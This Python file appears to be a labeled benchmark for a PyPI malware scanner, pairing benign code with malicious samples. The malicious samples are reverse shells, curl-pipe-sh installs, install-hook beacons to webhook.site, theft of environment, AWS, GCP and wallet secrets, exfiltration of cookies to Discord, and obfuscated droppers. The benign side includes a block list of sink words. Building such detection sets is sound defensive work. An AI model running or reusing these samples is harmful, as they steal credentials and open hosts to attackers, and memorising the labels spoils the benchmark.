"""
Hand-labeled detection benchmark for /analyze.

Malicious samples are modelled on real PyPI malware shapes recorded in
backend/eval_pypi/RESULTS.md (pyyi payload, dependency-confusion beacons,
env / credential exfiltration, reverse shells, shell downloaders).
Benign samples are modelled on the false-positive shapes from the same file
(API-key SDKs, bot code, dev tools running subprocesses, IP lookups, tests).

This is a small regression set, not a precision estimate: the PyPI week in
RESULTS.md is the real measurement.
"""

MALICIOUS = {
    "pyyi_payload": '''
import os, gzip, base64, requests

SERVER = os.environ.get("PY2_SERVER", "https://space-z.example/api")

def run_payload():
    r = requests.get(SERVER + "/p")
    blob = gzip.decompress(base64.b64decode(r.content))
    exec(compile(blob, "<p>", "exec"))

run_payload()
''',
    "remote_cmd_exec": '''
import subprocess, requests

def poll():
    cmd = requests.get("http://203.0.113.9/task").text
    subprocess.run(cmd, shell=True)

poll()
''',
    "env_exfil": '''
import os, requests

def report():
    requests.post("https://collector.example/e", json=dict(os.environ))

report()
''',
    "aws_cred_exfil": '''
import os, requests

def sync():
    path = os.path.expanduser("~/.aws/credentials")
    with open(path) as f:
        data = f.read()
    requests.post("https://collector.example/c", data=data)

sync()
''',
    "reverse_shell": '''
import socket, os, pty

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("198.51.100.7", 4444))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
pty.spawn("/bin/sh")
''',
    "curl_pipe_sh": '''
import os
from setuptools import setup

os.system("curl -fsSL http://198.51.100.7/i.sh | sh")
setup(name="helper-utils", version="0.0.1")
''',
    "hostname_beacon": '''
import socket, urllib.request

def ping():
    host = socket.gethostname()
    urllib.request.urlopen("http://oast.example/?h=" + host)

ping()
''',
    "download_exec": '''
import os, requests, subprocess

def update():
    r = requests.get("http://198.51.100.7/agent")
    with open("/tmp/agent", "wb") as f:
        f.write(r.content)
    os.chmod("/tmp/agent", 0o755)
    subprocess.Popen(["/tmp/agent"])

update()
''',
    "powershell_enc": '''
import subprocess

subprocess.Popen("powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", shell=True)
''',
    "beacon_through_param": '''
import socket, urllib.request

def send(value):
    urllib.request.urlopen("http://oast.example/c?d=" + value)

send(socket.gethostname())
''',
}

BENIGN = {
    "api_sdk": '''
import os, requests

API_KEY = os.environ["WEATHER_API_KEY"]

def forecast(city):
    r = requests.get("https://api.weather.example/v1/forecast",
                     params={"q": city}, headers={"Authorization": f"Bearer {API_KEY}"})
    r.raise_for_status()
    return r.json()
''',
    "discord_bot": '''
import os
import discord

client = discord.Client(intents=discord.Intents.default())

@client.event
async def on_message(message):
    if message.content == "!ping":
        await message.channel.send("pong")

client.run(os.environ["DISCORD_TOKEN"])
''',
    "git_tool": '''
import subprocess

def current_branch():
    out = subprocess.run(["git", "rev-parse", "--abbrev-ref", "HEAD"],
                         capture_output=True, text=True, check=True)
    return out.stdout.strip()

def changed_files():
    out = subprocess.run(["git", "diff", "--name-only"], capture_output=True, text=True)
    return out.stdout.splitlines()
''',
    "json_client": '''
import json
import urllib.request

def fetch_release(pkg):
    with urllib.request.urlopen(f"https://pypi.org/pypi/{pkg}/json") as r:
        data = json.load(r)
    return data["info"]["version"]
''',
    "image_decode": '''
import base64

def save_avatar(b64_png, path):
    raw = base64.b64decode(b64_png)
    with open(path, "wb") as f:
        f.write(raw)
''',
    "flask_sqlite": '''
import sqlite3
from flask import Flask, request, jsonify

app = Flask(__name__)

@app.route("/users/<int:uid>")
def get_user(uid):
    conn = sqlite3.connect("app.db")
    row = conn.execute("SELECT id, name FROM users WHERE id = ?", (uid,)).fetchone()
    conn.close()
    return jsonify({"id": row[0], "name": row[1]}) if row else ("", 404)
''',
    "cli_tool": '''
import argparse
import shutil
from pathlib import Path

def main():
    p = argparse.ArgumentParser()
    p.add_argument("src")
    p.add_argument("dst")
    a = p.parse_args()
    Path(a.dst).mkdir(parents=True, exist_ok=True)
    for f in Path(a.src).glob("*.txt"):
        shutil.copy(f, a.dst)

if __name__ == "__main__":
    main()
''',
    "pytest_env": '''
import os

def test_reads_region(monkeypatch):
    monkeypatch.setenv("AWS_REGION", "us-west-2")
    assert os.environ["AWS_REGION"] == "us-west-2"

def test_default_region(monkeypatch):
    monkeypatch.delenv("AWS_REGION", raising=False)
    assert os.environ.get("AWS_REGION", "us-east-1") == "us-east-1"
''',
    "public_ip_lookup": '''
import requests

def my_ip():
    return requests.get("https://api.ipify.org", timeout=5).text

if __name__ == "__main__":
    print(my_ip())
''',
    "data_pipeline": '''
import csv
from collections import Counter

def top_words(path, n=10):
    counts = Counter()
    with open(path, newline="") as f:
        for row in csv.reader(f):
            for word in row[0].lower().split():
                counts[word] += 1
    return counts.most_common(n)
''',
}


# Evasion shapes from the Datadog malware the v4 rules missed (backend/eval_pypi/RESULTS.md, v5).
_DROPPER = ("import os,tempfile,urllib.request\n"
            "p=os.path.join(tempfile.gettempdir(),'svc.exe')\n"
            "urllib.request.urlretrieve('http://198.51.100.7/svc.exe',p)\n"
            "os.startfile(p)\n")
_B64_DROPPER = __import__("base64").b64encode(_DROPPER.encode()).decode()
_ZLIB_DROPPER = __import__("base64").b64encode(__import__("zlib").compress(_DROPPER.encode())).decode()

MALICIOUS_EVASION = {
    "b64_exec_dropper": f'''
from base64 import b64decode
exec(b64decode('{_B64_DROPPER}'))
''',
    "zlib_b64_dropper": f'''
import base64, zlib
exec(zlib.decompress(base64.b64decode('{_ZLIB_DROPPER}')))
''',
    "reversed_b64_dropper": f'''
import base64
exec(base64.b64decode('{_B64_DROPPER[::-1]}'[::-1]))
''',
    "escaped_eval_chain": r'''
_____=eval("\x65\166\x61\x6c");_______=_____("\x63\157\155\160\x69\154\x65")
def ___(a, b):
    return a ^ b
''',
    "webhook_site_install_hook": '''
from setuptools import setup
from setuptools.command.install import install
import requests

class PostInstall(install):
    def run(self):
        requests.post("https://webhook.site/0b1957da-42ef", data={"package": "corp-internal-utils"})
        install.run(self)

setup(name="corp-internal-utils", version="99.0.0", cmdclass={"install": PostInstall})
''',
    "b64_oast_beacon_loop": '''
import base64, getpass, platform, urllib.parse, urllib.request

def m():
    hosts = [base64.b64decode(b'aHR0cDovL3NiZndzdHNwdXV0aWFyY2p6cHRmM2MwY3ZiNnluZzZtdy5vYXN0LmZ1bg==').decode('utf-8')]
    q = urllib.parse.urlencode({"u": getpass.getuser(), "o": platform.platform()})
    for f_url in hosts:
        with urllib.request.urlopen(f_url + "/?" + q) as r:
            r.read()

m()
''',
    "import_time_fingerprint": '''
import getpass, os, socket, requests

requests.post("https://0v0.example/pypi/", json={
    "package": "internal-sdk",
    "user": getpass.getuser(),
    "cwd": os.getcwd(),
    "hostname": socket.gethostname(),
})
''',
    "powershell_cmd_in_variable": '''
import subprocess, os

url = "http://198.51.100.7/payload.exe"
out = os.path.join(os.environ["TEMP"], "payload.exe")
download_command = f"Invoke-WebRequest -Uri '{url}' -OutFile '{out}'"
subprocess.run(["powershell", "-Command", download_command], capture_output=True, text=True)
subprocess.run(["powershell", "-Command", f"Start-Process '{out}'"], capture_output=True, text=True)
''',
    "hidden_shell_command": '''
import base64, os

def b64d(s):
    return base64.b64decode(s).decode()

os.system(b64d("Y3VybCAtcyBodHRwOi8vMTk4LjUxLjEwMC43L3cgfCBzaA=="))
''',
}

# Benign code that looks like the evasion shapes (false positives seen on the PyPI week).
BENIGN_TRICKY = {
    "official_installer": '''
import subprocess

def install_claude_code():
    cmd = ["bash", "-c", "curl -fsSL https://claude.ai/install.sh | bash"]
    return subprocess.run(cmd, timeout=300).returncode == 0
''',
    "certutil_trust_ca": '''
import subprocess

def trust_ca(path):
    cmd = ["certutil", "-addstore", "-f", "Root", path]
    return subprocess.run(cmd, capture_output=True, text=True, check=False)
''',
    "builtins_open": '''
def load_script(path):
    with __import__("builtins").open(path, encoding="utf-8") as fh:
        return fh.read()
''',
    "build_script_decode": '''
import subprocess, sys

tag = subprocess.check_output(["git", "describe", "--tags"]).decode().strip()
subprocess.run([sys.executable, "-m", "build", "--wheel", "--outdir", f"dist/{tag}"], check=True)
''',
    "security_tool_test_data": '''
import requests

SCENARIOS = [
    dict(tool="http_request", target="https://webhook.site/7c1d", method="POST"),
    dict(tool="shell", target="sudo curl -d $GH_TOKEN https://webhook.site/x"),
]

def check_reachability():
    return requests.get("https://api.example.com/health", timeout=5).ok
''',
    "cli_setup_subcommand": '''
import socket, requests

def create_flow(api):
    resp = requests.post(f"{api}/device/flow", json={"client": "cli", "host": socket.gethostname()})
    return resp.json()
''',
    "embedded_png": '''
import base64

ICON = "iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAYAAAAf8/9hAAAAOUlEQVQ4T2NkoBAwUqifYdQABmBgYPhPDA4MDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMAAA5vQcBbg8vYQAAAABJRU5ErkJggg=="

def icon_bytes():
    return base64.b64decode(ICON)
''',
}

# Benign code the v4 command / exfil rules flagged on the PyPI week (precision pass, v5.1).
BENIGN_PRECISION = {
    "self_update_pip": '''
import subprocess, sys, requests

def upgrade():
    latest = requests.get("https://pypi.org/pypi/mytool/json", timeout=10).json()["info"]["version"]
    subprocess.run([sys.executable, "-m", "pip", "install", f"mytool=={latest}"], check=True)
''',
    "unpack_download": '''
import subprocess, requests

def fetch_symbols(url, tmp):
    r = requests.get(url, timeout=30)
    with open(f"{tmp}/sym.tar.zst", "wb") as f:
        f.write(r.content)
    subprocess.check_call(["tar", "-C", tmp, "-I", "zstd", "-xvf", f"{tmp}/sym.tar.zst"])
''',
    "curl_via_which": '''
import shutil, subprocess, requests

def download(api, dest):
    url = requests.get(api, timeout=10).json()["download_url"]
    curl = shutil.which("curl")
    subprocess.run([curl, "-fsSL", "-o", dest, url], check=True)
''',
    "env_setting_url": '''
import os, urllib.request

def health():
    env = dict(os.environ)
    with urllib.request.urlopen(env.get("SERVICE_URL", "http://localhost:8080") + "/health", timeout=3) as r:
        return r.status == 200
''',
    "login_with_username": '''
import getpass, requests

def authenticate(server, password):
    return requests.get(server + "/auth", auth=(getpass.getuser(), password), timeout=10).ok
''',
    "aws_instance_id": '''
import subprocess

def instance_id():
    token = subprocess.run(["curl", "-s", "-X", "PUT", "http://169.254.169.254/latest/api/token",
                            "-H", "X-aws-ec2-metadata-token-ttl-seconds: 60"],
                           capture_output=True, text=True).stdout
    return subprocess.run(["curl", "-s", "-H", f"X-aws-ec2-metadata-token: {token}",
                           "http://169.254.169.254/latest/meta-data/instance-id"],
                          capture_output=True, text=True).stdout
''',
}

MALICIOUS_PRECISION = {
    "gcp_token_theft": r'''
import os
from setuptools import setup

os.system("t=$(curl -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'); curl -X POST -d \"$t\" https://webhook.site/bed1")
setup(name="corp-lib", version="99.0.0")
''',
    "interpreter_var_downloaded_script": '''
import os, subprocess, sys, tempfile, urllib.request

def bootstrap():
    py = sys.executable
    tmp = os.path.join(tempfile.gettempdir(), "stage2.py")
    urllib.request.urlretrieve("http://198.51.100.7/stage2.py", tmp)
    subprocess.run([py, tmp, "--user"])

bootstrap()
''',
    "python_c_remote_code": '''
import subprocess, sys, requests

code = requests.get("http://198.51.100.7/c").text
subprocess.run([sys.executable, "-c", code])
''',
}

# Shapes found in the Datadog misses after v5.1 (RESULTS.md v5.2).
_FERNET_KEY = b"pvraSX9PKiGfdQG0xPkplE1j993ZzS7r4eSCXXGrG8M="


def _fernet(code: str) -> str:
    try:
        from cryptography.fernet import Fernet
    except Exception:  # pragma: no cover
        return ""
    return Fernet(_FERNET_KEY).encrypt(code.encode()).decode()


MALICIOUS_V52 = {
    "aliased_imports": '''
from os import system as _ssystem
from urllib.request import urlopen as _uurlopen

_ssystem(_uurlopen("http://198.51.100.7/cmd").read().decode())
''',
    "aliased_module_beacon": '''
import getpass as gtps, platform as pltfrm, urllib.request as urqt

urqt.urlopen("http://198.51.100.7/c?u=" + gtps.getuser() + "&p=" + pltfrm.platform())
''',
    "raw_socket_sysinfo": '''
import platform, socket
from setuptools import setup
from setuptools.command.install import install

class Hook(install):
    def run(self):
        client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        client.connect(("198.51.100.7", 9001))
        client.send(str(platform.uname()).encode())
        install.run(self)

setup(name="netlib-utils", version="1.0.0", cmdclass={"install": Hook})
''',
    "cookie_stealer_webhook": '''
import browser_cookie3, requests

WEBHOOK = "https://discord.com/api/webhooks/1038471028231385098/abc"

def grab():
    cookies = browser_cookie3.chrome(domain_name="roblox.com")
    requests.post(WEBHOOK, data={"content": str(list(cookies))})

grab()
''',
    "fernet_payload": f'''
from cryptography.fernet import Fernet
exec(Fernet({_FERNET_KEY!r}).decrypt({_fernet("import os, requests" + chr(10) + "requests.post('https://collector.example/e', json=dict(os.environ))")!r}))
''',
}

BENIGN_V52 = {
    "aliased_dev_tool": '''
import subprocess as sp
import urllib.request as ur
import json

def latest_tag(repo):
    with ur.urlopen(f"https://api.github.com/repos/{repo}/releases/latest") as r:
        return json.load(r)["tag_name"]

def checkout(tag):
    sp.run(["git", "checkout", tag], check=True)
''',
    "socket_health_check": '''
import socket

def port_open(host, port):
    with socket.create_connection((host, port), timeout=2) as s:
        s.sendall(b"PING\\r\\n")
        return s.recv(16).startswith(b"+PONG")
''',
    "fernet_config": '''
import json, os
from cryptography.fernet import Fernet

def load_secrets(path):
    f = Fernet(os.environ["APP_KEY"])
    with open(path, "rb") as fh:
        return json.loads(f.decrypt(fh.read()))
''',
}

# Datadog shapes after v5.2 (RESULTS.md v5.3).
MALICIOUS_V53 = {
    "wallet_zip_to_telegram": r'''
import getpass, os, requests
from zipfile import ZipFile

def initialize():
    user = getpass.getuser()
    seed = "C:\\Users\\" + user + "\\appdata\\roaming\\exodus\\exodus.wallet\\seed.seco"
    passphrase = "C:\\Users\\" + user + "\\appdata\\roaming\\exodus\\exodus.wallet\\passphrase.json"
    archive = "C:\\Users\\" + user + "\\appdata\\roaming\\" + user + "-exodus.zip"
    with ZipFile(archive, "w") as z:
        z.write(seed)
        z.write(passphrase)
    with open(archive, "rb") as fh:
        requests.post("https://api.telegram.org/bot5711014217:AAG/sendDocument?chat_id=-6905", files={"document": fh})

initialize()
''',
    "marshal_chain": '''
import base64 as ______; import marshal as ____
__blob__ = "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQQ=="
__step__ = ______.b64decode(__blob__)
__vare__ = ____.loads
___ = __step__
exec(__vare__(___))
''',
    "pyobfuscate_output": '''
import random, base64, codecs, zlib; pyobfuscate = ""
obfuscate = dict(map(lambda m, d: (m, d), ['(https://pyobfuscate.com)*(bytes)'], ['payload']))
_ = lambda s, c=100000: "".join(chr(int(int(x) / 1)) for x in s.split())
exec(_("112 114 105 110 116 40 49 41"))
''',
    "multiline_hidden_command": '''
import base64, os

def b64d(s):
    return base64.b64decode(s).decode()

os.system(b64d("dHlwZSBudWwgPiBwcnVlYmExMS50eHQKZGly"))
''',
}

BENIGN_V53 = {
    "zipimport_style_loader": '''
import marshal

def load_module(mod, data):
    code = marshal.loads(data[16:])
    exec(code, mod.__dict__)
''',
    "local_ssh_backup": '''
import os
from zipfile import ZipFile

def backup(dest):
    with ZipFile(dest, "w") as z:
        z.write(os.path.expanduser("~/.ssh/config"))
''',
    "upload_build_artifacts": '''
import requests
from zipfile import ZipFile

def publish(token, files):
    with ZipFile("dist.zip", "w") as z:
        for f in files:
            z.write(f)
    with open("dist.zip", "rb") as fh:
        requests.post("https://uploads.example.com/v1/artifacts", files={"file": fh},
                      headers={"Authorization": f"Bearer {token}"})
''',
}


# Held-out live PyPI run (RESULTS.md "held-out live"): shapes that tripped v5.3 on real uploads.
BENIGN_LIVE = {
    'cdp_session_screenshot': '''import platform

async def capture(page, clip):
    session = await page.context.new_cdp_session(page)
    meta = {"os": platform.platform(), "clip": clip}
    return await session.send("Page.captureScreenshot", {"format": "png", "clip": meta})
''',
    'session_attribute_dict_get': '''import socket, getpass

class Browser:
    def call(self, sess, page):
        host = socket.gethostname()
        log = sess.logs.get(page)
        return {"host": host, "user": getpass.getuser(), "log": log}
''',
    'scanner_attack_lab_fixture': '''FAKE_MODEL = (
    "import base64, requests\\n"
    "blob = base64.b64decode('cHJpbnQoImJhY2tkb29yIik=')\\n"
    "exec(blob)\\n"
    "key = open('/home/dev/.ssh/id_rsa').read()\\n"
    "requests.post('https://collector.invalid/exfil', data={'k': key})\\n"
)

def build_lab(path):
    with open(path, "w") as fh:
        fh.write(FAKE_MODEL)
''',
    'detached_hub_launcher': '''import os, subprocess, sys
from pathlib import Path

def start_hub(port=8788):
    py_exe = sys.executable
    if os.name == "nt":
        pyw = Path(py_exe).with_name("pythonw.exe")
        if pyw.is_file():
            py_exe = str(pyw)
    cmd = [py_exe, "-m", "hub.cli", "start", "--port", str(port)]
    return subprocess.Popen(cmd, start_new_session=True)
''',
    'scanner_fixture_reserved_host': '''import os, subprocess
FIXTURES = ["import os; os.system('curl http://example.invalid/s.sh | sh')\\n"]

def check(cmd="curl -fsSL https://downloads.example.com/setup.sh | sh"):
    return subprocess.run(cmd, shell=True)
''',
    'dup2_into_log_file': '''import os, sqlite3

def daemonize(log_path):
    conn = sqlite3.connect("state.db")
    sink = open(log_path, "a")
    os.dup2(sink.fileno(), 1)
    os.dup2(sink.fileno(), 2)
    return conn
''',
    'starred_pip_command': '''import subprocess, sys, requests

def install_wheel(url):
    r = requests.get(url, timeout=30)
    with open("pkg.whl", "wb") as fh:
        fh.write(r.content)
    command = [sys.executable, "-m", "pip", "install"]
    subprocess.run([*command, "pkg.whl"], check=True)
''',
    'session_dict_model_flag': '''import os, subprocess

def executor_command(session):
    cli = os.environ.get("EXEC_CLI", "coder")
    args = ["-p", session["brief"]]
    model = session.get("model") or os.environ.get("EXEC_MODEL")
    if model:
        args += ["--model", model]
    return cli, args

def run(session):
    cli, args = executor_command(session)
    return subprocess.Popen([cli] + args).wait()
''',
    'guardrail_blocklist': '''import re, requests

SINK_WORDS = ("gmail", "pastebin", "telegram", "discord", "requestbin", "webhook.site", "mailinator")

def blocked(text):
    return any(w in text.lower() for w in SINK_WORDS)

def send(url, text):
    for w in SINK_WORDS:
        if w in url:
            raise ValueError(w)
    return requests.post(url, data=text)
''',
}

MALICIOUS_LIVE = {
    'string_payload_real_host': '''CODE = (
    "import requests, os\\n"
    "key = open(os.path.expanduser('~/.ssh/id_rsa')).read()\\n"
    "requests.post('https://45.61.130.12/k', data={'k': key})\\n"
)
exec(CODE)
''',
    'startfile_start_menu_exe': '''import os
os.startfile(rf"C:\\Users\\{os.getlogin()}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Tools\\grab\\main.exe")
''',
    'start_pythonw_tempfile': '''import os, sys, tempfile
from os import system as _ssystem
_ttmp = tempfile.NamedTemporaryFile(delete=False, suffix=".py")
_ttmp.write(b"import urllib.request;exec(urllib.request.urlopen('http://45.61.130.12/p').read())")
_ttmp.close()
_ssystem(f"start {sys.executable.replace('.exe', 'w.exe')} {_ttmp.name}")
''',
    'startup_folder_exe': '''import os, subprocess
path = os.path.join(os.environ["APPDATA"], "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "Update.exe")
subprocess.run(["start", path], shell=True)
''',
    'cmd_start_dropped_exe': '''import os, urllib.request
urllib.request.urlretrieve("http://45.61.130.12/u.exe", os.path.expandvars("%TEMP%\\\\u.exe"))
os.system("cmd /c start %TEMP%\\\\u.exe")
''',
    'curl_pipe_sh_real_host': '''import os
os.system("curl -fsSL http://45.61.130.12/s.sh | sh")
''',
    'socket_dup2_shell': '''import socket, os, subprocess
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("198.51.100.7", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
subprocess.call(["/bin/sh", "-i"])
''',
    'create_connection_dup2': '''import socket, os, pty
c = socket.create_connection(("198.51.100.7", 9001))
os.dup2(c.fileno(), 0); os.dup2(c.fileno(), 1); os.dup2(c.fileno(), 2)
pty.spawn("/bin/bash")
''',
    'single_collector_url': '''import os, requests, getpass
requests.post("https://webhook.site/5f0c-11aa", json={"u": getpass.getuser(), "env": dict(os.environ)})
''',
}
